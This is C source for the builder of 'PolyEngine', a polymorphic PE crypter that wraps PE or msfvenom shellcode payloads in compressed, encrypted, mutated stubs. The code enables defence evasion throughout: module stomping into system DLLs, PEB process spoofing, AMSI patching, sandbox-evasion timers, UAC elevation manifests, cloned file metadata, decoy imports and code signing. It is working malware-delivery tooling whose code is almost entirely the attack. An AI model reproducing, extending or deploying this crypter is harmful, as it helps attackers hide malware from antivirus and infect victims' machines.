    /* ---- 1. PE sanity: the loader itself must be a parseable PE32+ ------- */
    if (!ReadFileToBuffer(path, &fileBuf, &fileSize)) {
        printf("[!] FAIL: cannot read file (LastError=%lu)\n", GetLastError());
        goto cleanup;
    }
    if (fileSize < sizeof(IMAGE_DOS_HEADER) ||
        *(WORD*)fileBuf != IMAGE_DOS_SIGNATURE) {
        printf("[!] FAIL: not a PE (missing MZ header)\n");
        goto cleanup;
    }
    {
        DWORD              ntOff = (DWORD)((PIMAGE_DOS_HEADER)fileBuf)->e_lfanew;
        PIMAGE_NT_HEADERS64 pNt;

        if ((DWORD64)ntOff + sizeof(IMAGE_NT_HEADERS64) > fileSize) {
            printf("[!] FAIL: truncated PE headers (e_lfanew=%lu)\n", ntOff);
            goto cleanup;
        }
        pNt = (PIMAGE_NT_HEADERS64)(fileBuf + ntOff);
        if (pNt->Signature != IMAGE_NT_SIGNATURE) {
            printf("[!] FAIL: missing PE signature\n");
            goto cleanup;
        }
        if (pNt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
            printf("[!] FAIL: not PE32+ (optional header magic=0x%04X)\n",
                   pNt->OptionalHeader.Magic);
            goto cleanup;
        }
    }

    /* ---- 2. Exactly one RT_RCDATA; that is the payload ------------------
     * LOAD_LIBRARY_AS_DATAFILE only: image-resource mode would activate MUI
     * redirection and hide the payload behind a .mui lookup. */
    hMod = LoadLibraryExA(path, NULL, LOAD_LIBRARY_AS_DATAFILE);
    if (!hMod) {
        printf("[!] FAIL: cannot map file as data image (LastError=%lu)\n", GetLastError());
        goto cleanup;
    }

    EnumResourceNamesA(hMod, (LPCSTR)RT_RCDATA, VerifyCollectRcDataId, (LONG_PTR)&idCtx);
    if (idCtx.count != 1) {
        printf("[!] FAIL: expected exactly one RT_RCDATA resource, found %d\n",
               idCtx.count);
        goto cleanup;
    }
    resName = idCtx.isIntId ? MAKEINTRESOURCEA(idCtx.id) : idCtx.name;

    /* FindResourceA's LANG_NEUTRAL fallback is broken in datafile mode
     * (ERROR_RESOURCE_NAME_NOT_FOUND even when the entry exists), so resolve
     * the exact LANGID first and use FindResourceExA. */
    EnumResourceLanguagesA(hMod, (LPCSTR)RT_RCDATA, resName, VerifyCollectFirstLang, (LONG_PTR)&langId);

    hRes = FindResourceExA(hMod, (LPCSTR)RT_RCDATA, resName, langId);
    if (!hRes) {
        printf("[!] FAIL: cannot resolve RT_RCDATA payload (LastError=%lu)\n", GetLastError());
        goto cleanup;
    }
    {
        HGLOBAL hGlob = LoadResource(hMod, hRes);
        pData   = hGlob ? (BYTE*)LockResource(hGlob) : NULL;
        resSize = SizeofResource(hMod, hRes);
    }
    if (!pData || resSize == 0) {
        printf("[!] FAIL: cannot lock RT_RCDATA payload\n");
        goto cleanup;
    }

    if (idCtx.isIntId) printf("[+] RT_RCDATA id: %u (0x%04X)\n", (unsigned)idCtx.id, (unsigned)idCtx.id);
    else               printf("[+] RT_RCDATA name: %s\n", idCtx.name);

    /* ---- 3. Locate and validate the v2 footer ---------------------------- */
    if (!PayloadFormat_LocateFooter(pData, resSize, &footer, &encodedSize, &fmtErr)) {
        printf("[!] FAIL: no valid v2 footer (error %lu); v1/XTEA artifacts are not supported\n",
               fmtErr);
        goto cleanup;
    }

    decodedSize = PayloadFormat_DecodedSize(&footer);
    if (decodedSize == 0 || decodedSize > 0xFFFFFFFFu) {
        printf("[!] FAIL: invalid v2 decoded size\n");
        goto cleanup;
    }

    decoded = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, decodedSize);
    if (!decoded) {
        printf("[!] FAIL: cannot allocate v2 decode buffer\n");
        goto cleanup;
    }
    if (!PayloadFormat_DecodeRecords(pData, encodedSize, &footer,
                                     decoded, decodedSize, &fmtErr)) {
        printf("[!] FAIL: entropy decode failed (error %lu)\n", fmtErr);
        goto cleanup;
    }

    controlCipherSize = (SIZE_T)footer.control_plain_len + POLY_AEAD_TAG_LEN;
    if (!PayloadFormat_OpenControl(&footer, decoded, &meta, &fmtErr)) {
        printf("[!] FAIL: control AEAD authentication failed (error %lu)\n", fmtErr);
        goto cleanup;
    }
    if (!PayloadFormat_OpenPayload(&footer, decoded + controlCipherSize, &fmtErr)) {
        printf("[!] FAIL: payload AEAD authentication failed (error %lu)\n", fmtErr);
        goto cleanup;
    }

    if (meta.stub_size == 0 || meta.stub_size >= footer.payload_plain_len) {
        printf("[!] FAIL: metadata stubSize %lu not in (0, payload %lu)\n",
               meta.stub_size, footer.payload_plain_len);
        goto cleanup;
    }

    printf("[+] Format: v%u / ChaCha20-Poly1305\n", (unsigned)footer.format_version);
    printf("[+] Control record: %lu plaintext + %u tag bytes\n",
           footer.control_plain_len, (unsigned)POLY_AEAD_TAG_LEN);
    printf("[+] Payload record: %lu plaintext + %u tag bytes\n",
           footer.payload_plain_len, (unsigned)POLY_AEAD_TAG_LEN);
    printf("[+] Payload type: %s\n",
           (meta.flags & PAYLOAD_FLAG_IS_SHELLCODE) ? "shellcode (direct exec)" : "PE (RunPE)");
    printf("[+] origSize: %lu\n", meta.orig_size);
    printf("[+] stubSize: %lu\n", meta.stub_size);
    printf("[+] OK\n");
    ret = 0;

cleanup:
    if (decoded) SecureZeroMemory(decoded, decodedSize);
    if (decoded) HeapFree(GetProcessHeap(), 0, decoded);
    if (hMod)    FreeLibrary(hMod);
    if (fileBuf) HeapFree(GetProcessHeap(), 0, fileBuf);
    return ret;
}

int main(int argc, char* argv[]) {
  printf("=============================================\n");
  printf("# PolyEngine - Polymorphic Mutation Engine # \n");
  printf("#                PE Crypter                # \n");
  printf("#                                  By Razz # \n");
  printf("=============================================\n\n");

  /* --verify short-circuits the build path: it takes one path, never a
   * <input> <output> pair, and never touches BUILD_CONFIG. */
  if (argc >= 2 && _stricmp(argv[1], "--verify") == 0) {
      if (argc < 3) {
          fprintf(stderr, "[!] ERROR: --verify requires a file path\n");
          PrintUsage();
          return 1;
      }
      return VerifyPackedFile(argv[2]);
  }

  BUILD_CONFIG cfg;
  BuildConfig_Defaults(&cfg);
  DWORD exportHash = 0;   /* derived after key generation from cfg.exportName + key[0..3] */

  if (!ParseArgs(argc, argv, &cfg)) {
      PrintUsage();
      return 1;
  }

  if (!ResolveStubPath(&cfg))
      return 1;

  /* If --spoof-name was not provided, pick a random entry from the pool. */
  if (cfg.spoofExe[0] == '\0') {
      HCRYPTPROV hProv = 0;
      BYTE rndByte = 0;
      if (CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
          CryptGenRandom(hProv, 1, &rndByte);
          CryptReleaseContext(hProv, 0);
      }
      const char* picked = kSpoofPool[rndByte % SPOOF_POOL_SIZE];
      strncpy_s(cfg.spoofExe, sizeof(cfg.spoofExe), picked, sizeof(cfg.spoofExe) - 1);
      printf("[*] PEB spoof process: %s (random)\n", cfg.spoofExe);
  } else {
      printf("[*] PEB spoof process: %s (user-specified)\n", cfg.spoofExe);
  }

  /* STEP 1: Initialization API */
  printf("[*] Phase 1: NTAPI & Compression Initialization...\n");
  if (!InitCompressionApi()) {
    fprintf(stderr, "[!] ERROR: Couldn't initialize Compression APIs.\n");
    return 1;
  }

  /* STEP 2: Generating Key for Payload */
  printf("[*] Phase 2: Compound Cipher Key Generation...\n");
  COMPOUND_KEY cipherKey;
  GenerateCompoundKey(&cipherKey);
  printf("[+] Key: key1=0x%02X rotBits=%d key3=0x%02X key4=0x%02X\n",
         cipherKey.key1, cipherKey.rotBits, cipherKey.key3, cipherKey.key4);

  /* STEP 3: Reading Target payload (PE or raw shellcode) */
  printf("[*] Phase 3: Reading target payload: %s\n", cfg.targetPath);
  BYTE* rawTargetBuffer = NULL;
  DWORD rawTargetSize = 0;
  if (!ReadFileToBuffer(cfg.targetPath, &rawTargetBuffer, &rawTargetSize)) {
      fprintf(stderr, "[!] ERROR: Failed to read target file.\n");
      return 1;
  }
  printf("[+] Target file loaded (%lu bytes)\n", rawTargetSize);

  /* Auto-detect: real PE vs raw shellcode (possibly with MZ-prefix evasion).
   *
   * Naive "first two bytes == MZ" misclassifies modern msfvenom stageless raw
   * shellcode: 0x4D 0x5A is a REX.WRB prefix plus `pop r10`, an MZ lookalike
   * used as a prologue.  msfvenom goes further
   * and embeds an entire metsrv.dll PE structure after the executable stub,
   * so a real "PE\0\0" signature also exists at the offset that DOS header's
   * e_lfanew points to.  Both checks pass on what is structurally shellcode.
   *
   * Discriminating signal: the DOS header "reserved" region at bytes
   * 0x18-0x3B (lfarlc, ovno, res[4], oemid, oeminfo, res2[10]).  Genuine PE
   * files produced by MSVC/GCC/MinGW/etc. have these fields zero-initialised
   * with at most one non-zero byte (lfarlc typically = 0x40, fitting in a
   * single byte).  MSF-style MZ-prefix shellcode fills this entire range
   * with x64 instructions (push imm, call, mov rdx,...) so non-zero bytes
   * dominate.  A threshold of <=4 non-zero bytes cleanly separates the two
   * classes in practice (and tolerates the occasional non-standard PE).
   *
   * The entire pipeline (compress → inner-encrypt → mutate → v2 AEAD → .rsrc)
   * is identical for both formats — only the Stub execution path differs. */
  BOOL bIsRealPE = FALSE;
  if (rawTargetSize >= 0x40 &&
      rawTargetBuffer[0] == 'M' && rawTargetBuffer[1] == 'Z')
  {
      DWORD e_lfanew = *(DWORD*)(rawTargetBuffer + 0x3C);
      if (e_lfanew != 0 && (e_lfanew + 4) <= rawTargetSize) {
          DWORD ntSig = *(DWORD*)(rawTargetBuffer + e_lfanew);
          /* IMAGE_NT_SIGNATURE = 0x00004550 ("PE\0\0") */
          if (ntSig == 0x00004550) {
              int nonZeroCount = 0;
              for (int i = 0x18; i < 0x3C; i++) {
                  if (rawTargetBuffer[i] != 0) nonZeroCount++;
              }
              if (nonZeroCount <= 4) bIsRealPE = TRUE;
          }
      }
  }

  if (bIsRealPE) {
      /* Validate what RunPE will require at runtime.  Without this the build
       * succeeds and the payload dies silently: RunPE rejects PE32 with 106 and
       * LOADER_EXIT maps every code to 0 in Release, so the operator gets a
       * well-formed exe that does nothing. */
      DWORD eLfanew = *(DWORD*)(rawTargetBuffer + 0x3C);
      if (eLfanew + sizeof(IMAGE_NT_HEADERS) > rawTargetSize) {
          fprintf(stderr, "[!] ERROR: truncated PE headers (e_lfanew=%lu, file=%lu bytes)\n",
                  eLfanew, rawTargetSize);
          SecureZeroMemory(rawTargetBuffer, rawTargetSize);
          HeapFree(GetProcessHeap(), 0, rawTargetBuffer);
          return 1;
      }
      PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(rawTargetBuffer + eLfanew);

      if (pNt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
          fprintf(stderr, "[!] ERROR: payload machine 0x%04X is not x64 (0x8664) - RunPE cannot map it\n",
                  pNt->FileHeader.Machine);
          SecureZeroMemory(rawTargetBuffer, rawTargetSize);
          HeapFree(GetProcessHeap(), 0, rawTargetBuffer);
          return 1;
      }
      if (pNt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
          fprintf(stderr, "[!] ERROR: payload is PE32 (Magic 0x%04X), RunPE requires PE32+\n",
                  pNt->OptionalHeader.Magic);
          SecureZeroMemory(rawTargetBuffer, rawTargetSize);
          HeapFree(GetProcessHeap(), 0, rawTargetBuffer);
          return 1;
      }
      if (pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size == 0) {
          fprintf(stderr, "[!] ERROR: payload has no base relocations - RunPE maps at an arbitrary\n"
                          "             address and would crash on the first absolute reference\n");
          SecureZeroMemory(rawTargetBuffer, rawTargetSize);
          HeapFree(GetProcessHeap(), 0, rawTargetBuffer);
          return 1;
      }
      if (cfg.exportName[0] != '\0' &&
          !(pNt->FileHeader.Characteristics & IMAGE_FILE_DLL)) {
          fprintf(stderr, "[!] WARNING: --export applies to DLL payloads only - ignored for this EXE\n");
      }

      /* AMSI only scans .NET / script content.  Patching AmsiScanBuffer for a
       * native payload gains nothing and leaves a behavioural signature, so the
       * Stub patches only when this bit is set. */
      if (pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR].VirtualAddress != 0) {
          cfg.opsecFlags |= PAYLOAD_FLAG_AMSI_PATCH;
          printf("[*] .NET payload (COM descriptor present) - AMSI patch enabled\n");
      } else if (cfg.opsecFlags & PAYLOAD_FLAG_AMSI_PATCH) {
          printf("[*] --amsi: AMSI patch forced for a native payload\n");
      } else {
          printf("[*] Native payload - AMSI patch skipped (use --amsi to force)\n");
      }
  }

  if (!bIsRealPE) {
      cfg.opsecFlags |= PAYLOAD_FLAG_IS_SHELLCODE;
      if (rawTargetSize >= 2 && rawTargetBuffer[0] == 'M' && rawTargetBuffer[1] == 'Z') {
          printf("[*] Payload type: raw shellcode (MZ-prefix evasion: DOS header is x64 code) - stub will execute directly\n");
      } else {
          printf("[*] Payload type: raw shellcode (no MZ header) - stub will execute directly\n");
      }
      if (cfg.exportName[0] != '\0' || cfg.exportArg[0] != '\0') {
          fprintf(stderr, "[!] WARNING: --export/--arg ignored for shellcode payloads\n");
      }
      /* --export / --arg are meaningless for shellcode; clear */
      exportHash       = 0;
      cfg.exportArg[0] = '\0';
  } else {
      printf("[*] Payload type: PE (valid MZ + PE headers + clean DOS reserved area) - stub will use RunPE\n");
  }

  /* STEP 4: Compressing Target PE (LZNT1) */
  printf("[*] Phase 4: Compressing target payload (PE or shellcode, LZNT1)...\n");
  BYTE* compressedBuffer = NULL;
  ULONG compressedSize = 0;
  if (!CompressPayload(rawTargetBuffer, rawTargetSize, &compressedBuffer, &compressedSize)) {
      fprintf(stderr, "[!] ERROR: Failed to compress payload.\n");
      SecureZeroMemory(rawTargetBuffer, rawTargetSize);
      HeapFree(GetProcessHeap(), 0, rawTargetBuffer);
      return 1;
  }
  printf("[+] Payload compressed: %lu -> %lu bytes\n", rawTargetSize, compressedSize);

  /* Zero and free the raw PE — the plaintext payload is no longer needed */
  SecureZeroMemory(rawTargetBuffer, rawTargetSize);
  HeapFree(GetProcessHeap(), 0, rawTargetBuffer);
  rawTargetBuffer = NULL;

  /* STEP 5: Encrypting payload */
  printf("[*] Phase 5: Encrypting payload...\n");
  CompoundEncrypt(compressedBuffer, compressedSize, &cipherKey);
  printf("[+] Payload encrypted successfully!\n");

  /* STEP 6: Decryptor Mutation — cipherKey must still be valid here so
   * MutateDecryptor can embed the correct decryption key into the stub.
   * Zero it only after mutation completes. */
  printf("[*] Phase 6: Decryptor Mutation...\n");
  MUTATED_SHELLCODE mutated = {0};
  if (!MutateDecryptor(compressedBuffer, compressedSize, &cipherKey, &mutated)) {
    fprintf(stderr, "[!] ERROR: MutateDecryptor failed\n");
    SecureZeroMemory(&cipherKey, sizeof(cipherKey));
    HeapFree(GetProcessHeap(), 0, compressedBuffer);
    return 1;
  }
  printf("[+] Mutation completed! Stub size: %zu bytes (Total: %zu)\n", mutated.stubSize, mutated.totalSize);

  /* Zero cipher key — key is now embedded in the mutated stub; no longer needed */
  SecureZeroMemory(&cipherKey, sizeof(cipherKey));

  /* STEP 7: v2 key material and nonces.
   *
   * The 32-byte key is embedded in the v2 footer.  ChaCha20-Poly1305 protects
   * the resource and authenticates it, but this remains an obfuscation layer,
   * not confidentiality against an analyst who possesses the binary. */
  printf("[*] Phase 7: Generating v2 key material and nonces...\n");
  BYTE payloadKey[POLY_AEAD_KEY_LEN] = { 0 };
  BYTE nonceControl[POLY_AEAD_NONCE_LEN] = { 0 };
  BYTE noncePayload[POLY_AEAD_NONCE_LEN] = { 0 };
  if (!GenerateBuildRandom(payloadKey, sizeof(payloadKey)) ||
      !GenerateBuildRandom(nonceControl, sizeof(nonceControl)) ||
      !GenerateBuildRandom(noncePayload, sizeof(noncePayload))) {
      fprintf(stderr, "[!] ERROR: CryptGenRandom failed for v2 key material.\n");
      HeapFree(GetProcessHeap(), 0, mutated.pBuffer);
      HeapFree(GetProcessHeap(), 0, compressedBuffer);
      return 1;
  }
  while (memcmp(nonceControl, noncePayload, sizeof(nonceControl)) == 0) {
      if (!GenerateBuildRandom(noncePayload, sizeof(noncePayload))) {
          fprintf(stderr, "[!] ERROR: CryptGenRandom failed for payload nonce.\n");
          SecureZeroMemory(payloadKey, sizeof(payloadKey));
          HeapFree(GetProcessHeap(), 0, mutated.pBuffer);
          HeapFree(GetProcessHeap(), 0, compressedBuffer);
          return 1;
      }
  }

  DWORD exportSeed = 0;
  memcpy(&exportSeed, payloadKey, sizeof(exportSeed));

  /* Compute export hash NOW — uses the first key DWORD as the per-build seed.
   * Stub reads the same value from the authenticated footer before wiping it. */
  if (cfg.exportName[0] != '\0' && !(cfg.opsecFlags & PAYLOAD_FLAG_IS_SHELLCODE)) {
      exportHash = BuilderDjb2A(cfg.exportName, exportSeed);
      printf("[+] Export hash: 0x%08X  (seed=key[0..3]=0x%08X, name=\"%s\")\n",
             exportHash, exportSeed, cfg.exportName);
  }
  SecureZeroMemory(cfg.exportName, sizeof(cfg.exportName));

  /* Build the plaintext metadata block.  It is sealed into control_record;
   * only the footer and the two AEAD tags are visible in the file. */
  PAYLOAD_METADATA_V2 meta;
  SecureZeroMemory(&meta, sizeof(meta));
  meta.orig_size = (DWORD)rawTargetSize;
  meta.stub_size = (DWORD)mutated.stubSize;
  meta.export_hash = exportHash;
  meta.dll_idx[0] = cfg.dll_indices[0];
  meta.dll_idx[1] = cfg.dll_indices[1];
  meta.dll_idx[2] = cfg.dll_indices[2];
  CopyBuildString(meta.export_arg, sizeof(meta.export_arg), cfg.exportArg);
  CopyBuildString(meta.spoof_exe, sizeof(meta.spoof_exe), cfg.spoofExe);
  CopyBuildString(meta.semaphore_name, sizeof(meta.semaphore_name),
                  cfg.semaphoreName[0] ? cfg.semaphoreName : NULL);
  meta.sleep_fwd_ms = cfg.sleepFwdMs;
  meta.uptime_min = cfg.uptimeMin;
  meta.hammer_ms = cfg.hammerMs;
  meta.flags = cfg.opsecFlags;

  printf("[*] Phase 8: ChaCha20-Poly1305 v2 envelope...\n");
  BYTE* resourceBuffer = NULL;
  DWORD resourceSize = 0;
  if (!BuildV2Resource(&meta, mutated.pBuffer, (DWORD)mutated.totalSize,
                       payloadKey, nonceControl, noncePayload,
                       &resourceBuffer, &resourceSize)) {
      fprintf(stderr, "[!] ERROR: Failed to build v2 resource.\n");
      SecureZeroMemory(payloadKey, sizeof(payloadKey));
      HeapFree(GetProcessHeap(), 0, mutated.pBuffer);
      HeapFree(GetProcessHeap(), 0, compressedBuffer);
      return 1;
  }
  SecureZeroMemory(&meta, sizeof(meta));
  SecureZeroMemory(payloadKey, sizeof(payloadKey));
  printf("[+] v2 resource built: %lu bytes (control + payload AEAD, entropy-encoded)\n",
         resourceSize);

  /* STEP 9: Verify that at least one preset DLL has an executable section
   *           large enough to hold the mutated decryptor.
   *
   * The stomp only ever needs `mutated.stubSize` bytes (the polymorphic decryptor
   * plus its landing site inside a RUNTIME_FUNCTION) — the payload blob itself is
   * never placed in the host's .text.  This check therefore compares against the
   * decryptor size, not the whole blob.
   *
   * This is a Builder-side sanity check only — Stub handles the failure
   * gracefully (tries the next DLL, returns NULL if all fail).  But the user
   * deserves a warning *before* shipping an exe that will silently crash.
   *
   * Implementation:
   *   - Mirror the same 11-DLL pool used by ModuleStomping.c.
   *   - For each of the 3 preset indices: LoadLibraryExA (DONT_RESOLVE_DLL_REFERENCES
   *     so we get a flat mapping with no side effects), walk PE sections, find the
   *     largest IMAGE_SCN_MEM_EXECUTE section, compare VirtualSize to stubSize.
   *   - FreeLibrary immediately after inspection.
   *   - If none of the three DLLs is large enough: print a prominent warning and
   *     suggest --preset RANDOM or a different preset. */
  {
      static const char* kDllPool[11] = {
          "xpsservices.dll",  /* 0 — PRINT   */
          "msi.dll",          /* 1 — PRINT   */
          "dbghelp.dll",      /* 2 — PRINT   */
          "winmm.dll",        /* 3 — MEDIA   */
          "dxgi.dll",         /* 4 — MEDIA   */
          "oleaut32.dll",     /* 5 — MEDIA   */
          "winhttp.dll",      /* 6 — NETWORK */
          "wtsapi32.dll",     /* 7 — NETWORK */
          "wlanapi.dll",      /* 8 — NETWORK */
          "bcrypt.dll",       /* 9 — CRYPTO  */
          "mshtml.dll",       /* 10 — WEB    */
      };

      printf("[*] Phase 9: Verifying preset DLL section sizes...\n");

      int anyFit = 0;
      for (int i = 0; i < 3; i++) {
          BYTE idx = cfg.dll_indices[i];
          if (idx >= 11) continue;

          const char* dllName = kDllPool[idx];
          /* DONT_RESOLVE_DLL_REFERENCES: flat file mapping, no DllMain, no imports */
          HMODULE hMod = LoadLibraryExA(dllName, NULL, DONT_RESOLVE_DLL_REFERENCES);
          if (!hMod) {
              printf("    [!] DLL[%d] %s: not found on this system (skipped)\n", idx, dllName);
              continue;
          }

          PBYTE pBase = (PBYTE)hMod;
          PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
          DWORD maxExecSize = 0;

          if (pDos->e_magic == IMAGE_DOS_SIGNATURE) {
              PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
              if (pNt->Signature == IMAGE_NT_SIGNATURE) {
                  PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
                  WORD nSec = pNt->FileHeader.NumberOfSections;
                  for (WORD s = 0; s < nSec; s++) {
                      if (pSec[s].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
                          if (pSec[s].Misc.VirtualSize > maxExecSize)
                              maxExecSize = pSec[s].Misc.VirtualSize;
                      }
                  }
              }
          }

          FreeLibrary(hMod);

          if (maxExecSize >= (DWORD)mutated.stubSize) {
              printf("    [+] DLL[%d] %-20s .text=%lu bytes  >= decryptor %zu bytes  OK\n",
                     idx, dllName, maxExecSize, mutated.stubSize);
              anyFit = 1;
          } else {
              printf("    [-] DLL[%d] %-20s .text=%lu bytes  <  decryptor %zu bytes  TOO SMALL\n",
                     idx, dllName, maxExecSize, mutated.stubSize);
          }
      }

      if (!anyFit) {
          fprintf(stderr,
              "\n[!] WARNING: None of the preset DLLs has an executable section large\n"
              "             enough for the decryptor (%zu bytes).\n"
              "             The packed exe will fail at runtime (module-stomp alloc).\n"
              "             Try a different preset:  --preset RANDOM / MEDIA / NETWORK / WEB\n\n",
              mutated.stubSize);
		  /* Warning only — we still proceed with the build, Stub will handle the failure gracefully. */
      }
  }

  /* STEP 10: Building Final PE */
  printf("[*] Phase 10: Building Final PE...\n");
  printf("[*] Module-stomp/overload preset: DLL pool indices [%u, %u, %u]\n",
         cfg.dll_indices[0], cfg.dll_indices[1], cfg.dll_indices[2]);
  BOOL bBuildOk = BuildInfectedPE(cfg.stubPath, cfg.outputPath,
                                  resourceBuffer, resourceSize);

  /* STEP 10.5: Manifest — must come AFTER BuildInfectedPE (Phase 10)
   * because Phase 10's BeginUpdateResourceA rewrites .rsrc entirely, erasing anything written
   * earlier.  Must come BEFORE SignPeWithPfx (Phase 12) so signing covers the manifest bytes.
   * Every build gets a manifest: requireAdministrator with --uac, asInvoker otherwise —
   * a total absence of RT_MANIFEST is itself a static anomaly. */
  if (bBuildOk) {
      int mRes;
      if (cfg.uacElevate) {
          printf("[*] Phase 10.5: Embedding UAC elevation manifest (requireAdministrator)...\n");
          mRes = EmbedUacManifest(cfg.outputPath);
      } else {
          printf("[*] Phase 10.5: Embedding default manifest (asInvoker)...\n");
          mRes = EmbedDefaultManifest(cfg.outputPath);
      }
      if (mRes != 0) {
          fprintf(stderr, "[!] Manifest embedding failed (code %d)\n", mRes);
          bBuildOk = FALSE;
      } else {
          printf("[+] Manifest embedded\n");
      }
  }

  /* STEP 11: Optional metadata cloning — must come AFTER BuildInfectedPE (Phase 10)
   * because BeginUpdateResource in Phase 10 rewrites the entire .rsrc section,
   * erasing any resources written earlier.  Must come BEFORE SignPeWithPfx (Phase 12)
   * so that the real signature can overwrite the cloned cert directory. */
  if (bBuildOk && cfg.cloneMetaPath) {
      printf("[*] Phase 11: Cloning metadata from %s\n", cfg.cloneMetaPath);
      int cloneRes = CloneMeta_Apply(cfg.outputPath, cfg.cloneMetaPath);
      if (cloneRes != 0) {
          fprintf(stderr, "[-] Metadata cloning failed (code %d)\n", cloneRes);
          bBuildOk = FALSE;
      }
  }

  /* STEP 11.5: Synthetic decoy import directory — MUST run after the LAST
   * BeginUpdateResource/EndUpdateResource cycle in the pipeline (Phases 10,
   * 10.5, 11): UpdateResource relocates sections on .rsrc growth and fixes up
   * only the RESOURCE and BASERELOC directories — DataDirectory[IMPORT] is
   * left stale.  Runs before signing (Phase 12) so the signature covers the
   * final layout.  Soft-skip when a cert table already exists (clone-meta):
   * appending past it would invalidate the cloned cert blob. */
  if (bBuildOk) {
      printf("[*] Phase 11.5: Building decoy import directory...\n");
      BYTE* pImg = NULL;
      DWORD imgSize = 0;
      if (!ReadFileToBuffer(cfg.outputPath, &pImg, &imgSize)) {
          fprintf(stderr, "[!] DecoyImports: failed to read output file\n");
          bBuildOk = FALSE;
      } else {
          if (DecoyImports_Apply(&pImg, &imgSize)) {
              if (!WriteBufferToFile(cfg.outputPath, pImg, imgSize)) {
                  fprintf(stderr, "[!] DecoyImports: failed to write output file\n");
                  bBuildOk = FALSE;
              }
          } else {
              printf("[!] DecoyImports skipped (cert table present or no section-header room)\n");
          }
          HeapFree(GetProcessHeap(), 0, pImg);
      }
  }

  /* STEP 12: Optional Authenticode signing — must come AFTER BuildInfectedPE (Phase 10)
   * and CloneMeta (Phase 11): signing rewrites the SECURITY directory and recalculates
   * the checksum; any further resource edits would invalidate the real signature. */
  if (bBuildOk && cfg.pfxPath) {
      printf("[*] Phase 12: Authenticode signing (PFX: %s%s)\n",
             cfg.pfxPath,
             (cfg.tsUrl && *cfg.tsUrl) ? ", with RFC 3161 timestamp" : ", no timestamp");
      if (SignPeWithPfx(cfg.outputPath, cfg.pfxPath, cfg.pfxPass, cfg.tsUrl)) {
          printf("[+] Signed successfully\n");
      } else {
          fprintf(stderr, "[!] Signing failed - output PE is unsigned but otherwise valid\n");
          bBuildOk = FALSE;
      }
  }

  /* STEP 13: Final PE checksum on every successful build.  StubMorph zeroes CheckSum (a valid but
   * conspicuous value; legit linked binaries carry a real one).  CloneMeta and
   * PeSigning already recompute it on their paths — this covers the default path
   * and is idempotent on the others.
   * NOTE: MapFileAndCheckSumA only COMPUTES — the value must be written into
   * OptionalHeader.CheckSum (e_lfanew + 24 + 64) explicitly. */
  if (bBuildOk) {
      DWORD headerSum = 0, checkSum = 0;
      if (MapFileAndCheckSumA(cfg.outputPath, &headerSum, &checkSum) == CHECKSUM_SUCCESS) {
          HANDLE hF = CreateFileA(cfg.outputPath, GENERIC_READ | GENERIC_WRITE, 0,
                                  NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
          if (hF != INVALID_HANDLE_VALUE) {
              BYTE dosHdr[0x40];
              DWORD rd = 0, wr = 0;
              if (ReadFile(hF, dosHdr, sizeof(dosHdr), &rd, NULL) && rd == sizeof(dosHdr)) {
                  DWORD eLfanew = *(DWORD*)(dosHdr + 0x3C);
                  if (SetFilePointer(hF, eLfanew + 24 + 64, NULL, FILE_BEGIN) != INVALID_SET_FILE_POINTER &&
                      WriteFile(hF, &checkSum, sizeof(checkSum), &wr, NULL) && wr == sizeof(checkSum)) {
                      printf("[+] Final PE checksum: 0x%08lX\n", checkSum);
                  } else {
                      fprintf(stderr, "[!] WARNING: failed to write CheckSum field\n");
                  }
              }
              CloseHandle(hF);
          } else {
              fprintf(stderr, "[!] WARNING: CheckSum computed but file reopen failed\n");
          }
      } else {
          fprintf(stderr, "[!] WARNING: MapFileAndCheckSumA failed — CheckSum left as-is\n");
      }
  }

  if (bBuildOk) {
      printf("\n[+] === You're good to go! Build finished. ===\n");
      printf("[+] Saved as: %s\n", cfg.outputPath);
  } else {
      fprintf(stderr, "\n[!] === Build failed. ===\n");
  }

  /* Cleanup — zero sensitive buffers before freeing.  The v2 footer key is
   * public by design (embedded in the artifact), but the plaintext staging
   * buffers are still wiped. */
  if (resourceBuffer) {
      SecureZeroMemory(resourceBuffer, resourceSize);
      HeapFree(GetProcessHeap(), 0, resourceBuffer);
  }
  if (mutated.pBuffer) {
      SecureZeroMemory(mutated.pBuffer, mutated.totalSize);
      HeapFree(GetProcessHeap(), 0, mutated.pBuffer);
  }
  if (compressedBuffer) {
      SecureZeroMemory(compressedBuffer, compressedSize);
      HeapFree(GetProcessHeap(), 0, compressedBuffer);
  }

  return bBuildOk ? 0 : 1;
}
